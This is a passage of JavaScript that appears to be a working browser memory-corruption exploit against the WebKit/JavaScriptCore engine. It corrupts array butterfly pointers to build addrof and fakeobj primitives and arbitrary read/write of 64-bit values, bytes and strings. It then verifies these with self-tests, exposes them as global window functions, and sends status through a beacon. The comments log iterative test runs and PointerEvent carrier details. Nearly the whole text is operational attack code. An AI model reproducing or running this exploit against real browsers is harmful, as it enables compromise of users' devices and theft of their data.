        ca: HEX(CA ? CA.cell : null), cabf: HEX(CA ? CA.bf : null),
        cb: HEX(CB ? CB.cell : null), cbbf: HEX(CB ? CB.bf : null),
        xa: HEX(XA), bprop: HEX(Bprop), cellEl: HEX(cellEl), tried: pairTried }; } catch (e) {}
      try { env.beacon("wcell", JSON.stringify({ Wcell: HEX(null),
        ca: HEX(CA ? CA.cell : null), cabf: HEX(CA ? CA.bf : null),
        cb: HEX(CB ? CB.cell : null), cbbf: HEX(CB ? CB.bf : null),
        xa: HEX(XA), bprop: HEX(Bprop), cellEl: HEX(cellEl), tried: pairTried })); } catch (e) {}
      return fail("w.cell", { tried: pairTried });
    }
    /* point P2 itself at V's m_butterfly FIELD once, and keep it there
       forever: the field is then P2's element 0, so a retarget is written
       and verified by an element-0 access that needs no window at all and
       no IndexingHeader but V's own JSCell header at [Vcell]. */
    if (!ww(Wcell + 8n, Vcell + 8n)) return fail("w.p2", { Wcell: HEX(Wcell) });
    if (rr(Wcell + 8n) !== Vcell + 8n) return fail("w.p2v", { Buf: HEX(rr(Wcell + 8n)) });
    WOFF = 0n;
    if (!stg("4/P2", "4p2")) stage("4/P2", { Wcell: HEX(Wcell), Wbuf: HEX(Wbuf), field: HEX(Vcell + 8n), off: HEX(WOFF) });

    /* ---- 5. which JS array is which carrier (for fakeobj) ---- */
    CA.js[0] = CA.js; CB.js[0] = CA.js;
    var hcell = rr(CA.bf);
    if (!isPtr(hcell)) return fail("hcell", { hcell: HEX(hcell),
      ca: HEX(CA.cell), cb: HEX(CB.cell), bf: HEX(CA.bf) });
    var cjs = (hcell === CA.cell) ? CA.js : CB.js;
    var cjs2 = (cjs === CA.js) ? CB.js : CA.js;
    if (cjs === cjs2) return fail("carriers.js");
    var cjsok = (hcell === CA.cell) || (rr(CB.bf) === CB.cell);
    if (!cjsok) {
      /* both carriers are address-valid but neither JS object is the one the
         slot describes: keep going on the addresses, log the mismatch */
      log("W18 WARN carrier JS identity not confirmed hcell=" + HEX(hcell) +
          " ca=" + HEX(CA.cell) + " cb=" + HEX(CB.cell));
    }
    CA.cell = hcell;
    if (!stg("5/carrier-js", "5cjs")) stage("5/carrier-js", { hcell: HEX(hcell), ca: HEX(CA.cell), cb: HEX(CB.cell),
      cjs: (cjs === CA.js ? "A" : "B"), cjs2: (cjs2 === CA.js ? "A" : "B"), ok: cjsok });

    /* ---- 6. D: the raw-bits carrier for fakeobj ---- */
    D = [0.5, 1.5];
    D[0] = 0.5;
    CA.js[0] = D; CB.js[0] = D;
    var Dcell = rr(CA.bf);
    if (!isPtr(Dcell)) return fail("d.cell", { Dcell: HEX(Dcell) });
    var Dbuf = rr(Dcell + 8n);
    if (!isAddr(Dbuf)) return fail("d.buf", { Dbuf: HEX(Dbuf) });
    if (!stg("6/D", "6d")) stage("6/D", { Dcell: HEX(Dcell), Dbuf: HEX(Dbuf) });

    /* ---- 7. the public primitives ---- */
    function addrof(o) {
      cjs[0] = o;
      var a = rr(CA.bf);
      if (!S.quiet) log("addrof(" + fmt(o) + ") -> " + HEX(a));
      return a;
    }
    function fakeobj(cell) {
      if (!isPtr(cell)) {
        elog("fakeobj(" + HEX(cell) + "): not a JSCell pointer");
        return null;
      }
      D[0] = f64(cell);
      if (!ww(CB.cell + 8n, Dbuf)) {
        elog("fakeobj(" + HEX(cell) + "): cannot point the carrier");
        return null;
      }
      var f = null;
      try { f = cjs2[0]; }
      catch (e) { elog("fakeobj(" + HEX(cell) + "): " + String(e)); f = null; }
      finally { ww(CB.cell + 8n, CB.bf); }
      if (!S.quiet) log("fakeobj(" + HEX(cell) + ") -> " + fmt(f));
      return f;
    }
    function setV(a) {
      if (!isAddr(a) || (a & 7n) !== 0n) return false;
      if (!tgt(a)) return false;
      return true;
    }
    function clearV() { return tgt(RHOME); }   /* nc90: home, not hardcoded XA */
    function read64(a) {
      var v = wr(a);
      if (!S.quiet) log("read64(" + HEX(a) + ") -> " + HEX(v));
      return v;
    }
    function write64(a, q) {
      var r = ww(a, q);
      if (!S.quiet) log("write64(" + HEX(a) + ", " + HEX(q) + ") -> " + r);
      return r;
    }
    function read64Any(a) {
      var v = rr(a);
      if (!S.quiet) log("read64Any(" + HEX(a) + ") -> " + HEX(v) +
          " delta=" + (a < XA ? "-" + HEX(XA - a) : "+" + HEX(a - XA)));
      return v;
    }
    function write64Any(a, q) {
      if (!isAddr(a) || (a & 7n) !== 0n) return false;
      /* nc66h: safe in-window window write only when the 4 GiB header is live
         (ARR.length == PUB); tagged or out-of-window pointers take the retarget
         path below.  Pre-repair the stale header reads 131073 -> skipped. */
      if (P2OK() && fieldOf() === XA && inside(a) &&
          RGET(V, "length") === 0x20000000) {
        try { if (winWrite(a, q) && wr(a) === q) return true; } catch (e) {}
      }
      var d = f64(q);
      if (d !== d) { elog("write64Any(" + HEX(a) + "): NaN bits refused"); return false; }
      var r = false;
      /* nc66m follow-up (Guava review): mirror rr()'s base=a-8k / RIDX[k]
         retarget loop.  Element k with butterfly a-8k still stores the qword
         AT a, but stands on the IndexingHeader at a-8(k+1); k=0 alone fails
         when that rung is unusable and JSC grows the butterfly instead.  The
         readback makes a mis-landed store fail closed. */
      for (var k = 0; k < 4; k++) {
        var base = (k === 0) ? a : (a - 8n * BigInt(k));
        if (!isAddr(base)) break;
        if (!tgt(base)) continue;
        r = false;
        try { RSET(V, RIDX[k], d); r = true; }
        catch (e) { elog("write64Any(" + HEX(a) + "): " + String(e)); r = false; }
        untgt();
        if (r && rr(a) === q) break;
        r = false;
      }
      if (!S.quiet) log("write64Any(" + HEX(a) + ", " + HEX(q) + ") -> " + r);
      return r;
    }
    /* ---- 7b. nc90: the window park discipline ----
       The forged 4 GiB header at XA-8 is only dangerous while some object's
       butterfly points at XA: engine slow paths that touch that object between
       our operations (a putByIndex beyond public length scans the whole
       publicLength; nc85a/nc88a died exactly there, in microtasks drained at
       await boundaries).  disarmWin points V back at its real butterfly, so
       between phases V is an ordinary array and the dormant header at XA-8 is
       inert; armWin re-arms the window for a burst of window operations.  Both
       are one P2 element-0 write plus a readback -- no window dependency, no
       pool entry, safe in any state. */
    function armWin() {                     /* V's m_butterfly := XA */
      if (fieldOf() === XA) { RHOME = XA; return true; }
      if (!setField(XA) || fieldOf() !== XA) return false;
      RHOME = XA;
      return true;
    }
    function disarmWin() {                  /* V's m_butterfly := Barr (the real one) */
      var f = fieldOf();
      if (f === Barr) { RHOME = Barr; return true; }
      if (f !== XA || Barr === null) return false;
      if (!setField(Barr) || fieldOf() !== Barr) return false;
      RHOME = Barr;
      return true;
    }
    function winArmed() { return fieldOf() === XA; }

    function readBytes(addr, len) {
      if (typeof addr !== "bigint" || len < 0) return null;
      var start = addr - (addr & 7n);
      var total = Number(addr - start) + len;
      var qs = MCEIL(total / 8);
      var buf = new Uint8Array(qs * 8);
      for (var j = 0; j < qs; j++) {
        var a = start + BigInt(j) * 8n;
        var q = inside(a) ? wr(a) : rr(a);
        if (q === null) return null;
        U64[0] = q;
        for (var k = 0; k < 8; k++) buf[j * 8 + k] = U8[k];
      }
      var out = new Uint8Array(len);
      var off = Number(addr - start);
      for (var i = 0; i < len; i++) out[i] = buf[off + i];
      return out;
    }
    function writeBytes(addr, bytes, off, len) {
      if (typeof addr !== "bigint" || !bytes) return false;
      if (off === undefined) off = 0;
      if (len === undefined) len = bytes.length - off;
      if (len <= 0) return true;
      var start = addr - (addr & 7n);
      var total = Number(addr - start) + len;
      var qs = MCEIL(total / 8);
      var buf = readBytes(start, qs * 8);
      if (buf === null) return false;
      var o = Number(addr - start);
      for (var i = 0; i < len; i++) buf[o + i] = bytes[off + i];
      for (var j = 0; j < qs; j++) {
        var q = 0n;
        for (var b = 7; b >= 0; b--) q = (q << 8n) | BigInt(buf[j * 8 + b]);
        var a = start + BigInt(j) * 8n;
        var w = inside(a) ? ww(a, q) : write64Any(a, q);
        if (!w) return false;
      }
      if (!S.quiet) log("writeBytes(" + HEX(addr) + ", len=" + len + ") -> true");
      return true;
    }
    function read32(addr) {
      var b = readBytes(addr, 4);
      if (b === null) return null;
      var v = BigInt(b[0]) | (BigInt(b[1]) << 8n) | (BigInt(b[2]) << 16n) | (BigInt(b[3]) << 24n);
      if (!S.quiet) log("read32(" + HEX(addr) + ") -> " + HEX(v));
      return v;
    }
    function write32(addr, v) {
      var r = writeBytes(addr, [Number(v & 0xffn), Number((v >> 8n) & 0xffn),
                                Number((v >> 16n) & 0xffn), Number((v >> 24n) & 0xffn)]);
      if (!S.quiet) log("write32(" + HEX(addr) + ", " + HEX(v) + ") -> " + r);
      return r;
    }
    function readStr(addr, len) {
      var b = readBytes(addr, len);
      if (b === null) return null;
      var s = "";
      for (var i = 0; i < b.length; i++) s += FROMCC(b[i]);
      if (!S.quiet) log("readStr(" + HEX(addr) + ", " + len + ") -> " + JSON.stringify(s.slice(0, 60)));
      return s;
    }
    function writeStr(addr, s) {
      var b = [];
      for (var i = 0; i < s.length; i++) b.push(s.charCodeAt(i) & 0xff);
      var r = writeBytes(addr, b);
      if (!S.quiet) log("writeStr(" + HEX(addr) + ", " + JSON.stringify(s.slice(0, 60)) + ") -> " + r);
      return r;
    }

    function restoreVectors() {
      var r = {};
      r.pre = HEX(readField());
      r.v = tgt(XA) && readField() === XA;  /* V's m_butterfly, through P2 */
      r.post = HEX(readField());
      r.ca = ww(CA.cell + 8n, CA.bf) && rr(CA.cell + 8n) === CA.bf;
      r.cb = ww(CB.cell + 8n, CB.bf) && rr(CB.cell + 8n) === CB.bf;
      r.ok = !!(r.v && r.ca && r.cb && r.post === HEX(XA));
      return r;
    }
    function restoreAll() {
      var r = restoreVectors();
      r.w = ww(Wcell + 8n, Wbuf) && rr(Wcell + 8n) === Wbuf;
      WOFF = null;                          /* P2 is back on its own butterfly */
      r.ok = !!(r.ok && r.w);
      if (!S.quiet) log("RESTORE " + JSON.stringify(r));
      S.stage = "restored";
      if (S.quiet) qmark("rest");
      return r;
    }

    /* ---- 8. selfTest: the mechanics, on addresses that are always mapped ---- */
    function selfTest() {
      var out = { steps: [], t: Date.now() };
      stage("selftest");
      try {
        var o = document.body;
        var ad = addrof(o);
        out.got = HEX(ad); out.want = HEX(ad);
        if (!isPtr(ad)) return fail("st.addrof", { ad: HEX(ad) });
        var fo = fakeobj(ad);
        out.fake = fmt(fo);
        if (fo !== o) return fail("st.fakeobj", { fo: fmt(fo) });
        out.steps.push("addrof+fakeobj");
        if (!S.quiet) log("SELFTEST addrof+fakeobj ok, addrof(body)=" + HEX(ad));
        /* nc104: park-aware.  The nc90 discipline parks V at Barr
           (disarmWin) and the page's repair blocks oscillate
           armWin/disarmWin; RHOME tracks the current home (XA armed, Barr
           parked).  nc103a -- the FIRST successful install in the park era
           -- failed st.vbase with the field COHERENTLY at RHOME (the
           check's pre-park-era expectation was XA).  The pre-retarget
           expectation is the home, not XA. */
        out.pre = HEX(fieldOf());
        if (out.pre !== HEX(RHOME)) return fail("st.vbase", { pre: out.pre, home: HEX(RHOME) });
        var moved = XA + 0x1000n;
        if (!tgt(moved)) return fail("st.retarget", { f: HEX(fieldOf()) });
        out.moved = HEX(fieldOf());
        if (out.moved !== HEX(moved)) return fail("st.moved", { f: out.moved });
        out.steps.push("retarget");
        if (!untgt()) return fail("st.untarget", { f: HEX(fieldOf()) });
        out.back = HEX(fieldOf());
        if (out.back !== HEX(RHOME)) return fail("st.untargeted", { f: out.back });
        out.steps.push("untarget");
        var rr2 = restoreVectors();
        out.restore = rr2;
        if (!rr2.ok) return fail("st.restoreall", rr2);
        out.steps.push("restoreAll");
        if (!S.quiet) log("SELFTEST PASS " + JSON.stringify(out));
        return ok();
      } catch (e) {
        return fail("st.throw", { err: String(e && e.stack || e).slice(0, 200) });
      }
    }

    /* ---- 9. phaseC: out of the 512 MiB window ----
       evCell is below XA on this boot.  The retarget read needs a valid
       IndexingHeader at [a-8], so it reads at evCell+8 ([evCell] is EV's own
       JSCell header); the same qword is read independently through the
       chain's fake-node rd().  The marker write is verified through
       read64Any (the same P2 discipline, 0 pool), then restored and verified
       again.  Every retarget is paired with its restore. */
    async function phaseC() {
      var out = { stage: "phaseC", steps: [] };
      try {
        var ev = env.evCell;
        if (!isAddr(ev)) return { ok: false, err: "no-evCell", ev: HEX(ev) };
        /* nc66b: with the 4 GiB window evCell is usually inside [XA, END)
           (nc66a/nc67a), so the out-of-window proof uses a fresh ArrayWithDouble:
           its cell/butterfly are read via addrof + rr, its butterfly's own
           IndexingHeader is a real JSC one, and the marker write/restore proves
           read64Any/write64Any on an address outside the chain's window when
           the fresh allocation lands in the high JSC cage (reported in
           `outside`).  A new allocation can also land inside [XA,END), in which
           case `outside` is 0 but the same read/write/restore round-trip still
           proves the primitives. */
        /* nc66h: new Array + fill guarantees a real writable ArrayWithDouble
           with a valid IndexingHeader at probeArr.butterfly-8 (a literal
           [1.5,2.5] can remain copy-on-write, which made marker read-back null). */
        var probeArr = new Array(8);
        for (var pci = 0; pci < 8; pci++) probeArr[pci] = 1.5 + pci;
        var pc = addrof(probeArr);
        if (!isAddr(pc)) { out.ok = false; out.err = "pc"; return out; }
        var pb = rr(pc + 8n);
        var pbm = (typeof pb === "bigint") ? (pb & 0x7fffffffffn) : null;
        if (!isAddr(pb)) { out.ok = false; out.err = "pb"; return out; }
        var g0 = read64Any(pb);
        out.evCell = HEX(pc);
        out.origEv = HEX(ev);
        out.probe = HEX(pb);
        out.xa = HEX(XA);
        out.evOut = (ev < XA || ev >= END);
        out.outside = (pbm < XA || pbm >= END);
        out.below = pbm < XA;
        out.delta = (pbm < XA) ? ("-" + HEX(XA - pbm)) : ("+" + HEX(pbm - XA));
        out.at = HEX(pb);
        out.g = HEX(g0);
        out.ph = HEX(rr(pb - 8n));
        out.steps.push("out-read");
        if (g0 === null) { out.ok = false; out.err = "out-read"; return out; }
        var r = await rd('pl/rdout', pb);
        out.rd = r ? r.map(HEX) : null;
        /* nc104: the pool can be exhausted by the time phaseC runs (nc95a
           saw nopools in the repair reads; nc103a rd=null -> agree=false).
           A null rd is a SKIPPED cross-check, not a disagreement: the
           write64Any -> read64Any -> restore round-trip below is the
           primary verdict. */
        out.agree = (r === null) ? null : !!(r[0] === g0);
        if (r === null) out.skipAgree = "nopool";
        out.steps.push("independent-read");
        if (out.agree === false) { out.ok = false; out.err = "agree"; return out; }
        /* nc66k/l (nc79a/nc81a): NEVER index-write V=ARR through the page
           window writer for this probe.  The fake header at XA-8 can carry a
           small publicLength (131073 on Air) while vectorLength covers the
           probe index; an indexed SET at index=(pb-XA)/8 >= length grows and
           moves ARR's butterfly (nc79a), and write64Any's numeric RSET(V,0)
           likewise changed ARR.length to 0 (nc81a).  Use the retarget writer
           with the preallocated string index RIDX[0], on probeArr's own valid
           IndexingHeader at pb-8, and verify the round-trip through
           read64Any.  Keep the raw (possibly MTE-tagged) pb for memory ops;
           pbm is only for canonical range tests and reporting. */
        var l0 = null;
        try { l0 = RGET(V, "length"); } catch (e) { l0 = null; }
        out.len0 = (typeof l0 === "number") ? l0 : null;
        out.win = inside(pbm) ? 1 : 0;
        out.f0 = HEX(fieldOf());
        out.wrote = write64Any(pb, MARK);
        var back = read64Any(pb);
        out.back = HEX(back);
        out.markOk = (back === MARK);
        out.rest = write64Any(pb, g0);
        var after = read64Any(pb);
        out.after = HEX(after);
        out.restored = !!(out.rest && after !== null && after === g0);
        out.steps.push("out-write+restore");
        out.f1 = HEX(fieldOf());
        /* nc104: park-aware (RHOME, not XA -- see selfTest above) */
        if (fieldOf() !== RHOME) {
          try { out.vfix = untgt(); } catch (e) { out.vfix = false; }
        }
        try { var l1 = RGET(V, "length"); out.len1 = (typeof l1 === "number") ? l1 : null; }
        catch (e) { out.len1 = null; }
        out.vRestored = (fieldOf() === RHOME);
        out.ok = !!(out.agree !== false && out.markOk && out.restored && out.vRestored);
        if (!S.quiet) log("PHASEC " + (out.ok ? "PASS" : "FAIL") + " " + JSON.stringify(out));
        return out;
      } catch (e) {
        out.ok = false;
        out.err = String(e && e.stack || e).slice(0, 240);
        if (!S.quiet) elog("PHASEC ERROR " + out.err);
        return out;
      }
    }

    function restorePublic() {
      var r = restoreAll();
      if (r.ok) {
        S.ready = false;
        S.status = "restored";
        window.w18ready = false;
        window.w18status = S.status;
      } else {
        fail("restore", r);
      }
      return r;
    }

    /* ---- 10. expose; every public call is logged, errors to console.error ---- */
    var PUB = {
      addrof: addrof, fakeobj: fakeobj, read64: read64, write64: write64,
      read32: read32, write32: write32, readBytes: readBytes, writeBytes: writeBytes,
      readStr: readStr, writeStr: writeStr,
      retarget: setV, restorePtr: clearV,
      read64Any: read64Any, write64Any: write64Any,
      armWin: armWin, disarmWin: disarmWin, winArmed: winArmed,
      selfTest: selfTest, phaseC: phaseC, restore: restorePublic
    };
    KEYS(PUB).forEach(function (n) {
      var fn = PUB[n];
      if (typeof window[n] === "function" && window[n].__w18stub !== true) {
        if (!S.quiet) log("LEAVE existing window." + n + " in place");
        return;
      }
      window[n] = function () {
        if (S.quiet) {
          var an = arguments.length;
          if (an === 0) return fn();
          if (an === 1) return fn(arguments[0]);
          if (an === 2) return fn(arguments[0], arguments[1]);
          if (an === 3) return fn(arguments[0], arguments[1], arguments[2]);
          if (an === 4) return fn(arguments[0], arguments[1], arguments[2], arguments[3]);
          return RAPPLY(fn, null, arguments);
        }
        var args = Array.prototype.slice.call(arguments);
        try {
          var r = fn.apply(null, args);
          if (!S.quiet) log("CALL " + n + "(" + args.map(fmt).join(", ") + ") -> " + fmt(r));
          return r;
        } catch (e) {
          if (!S.quiet) elog("CALL " + n + " threw: " + String(e && e.stack || e));
          throw e;
        }
      };
    });

    window.w18info = {
      version: VERSION,
      stage: "installed",
      status: "installed",
      base: HEX(XA),
      end: HEX(END),
      bnd: HEX(B),
      carrier: env.carrier || { name: "PointerEvent", size: 408, resolver: 416, mTarget: 0x38 },
      evCell: HEX(env.evCell),
      Hcell: HEX(CA.cell),
      H2cell: HEX(CB.cell),
      Hbuf: HEX(CA.bf),
      H2buf: HEX(CB.bf),
      Wcell: HEX(Wcell),
      src: src,
      ua: window.w18info.ua,
      href: window.w18info.href
    };
    S.status = "installed";
    window.w18ready = false;
    window.w18status = S.status;
    if (!stg("installed", "instd")) stage("installed", { info: window.w18info });
    return true;
  }
})();
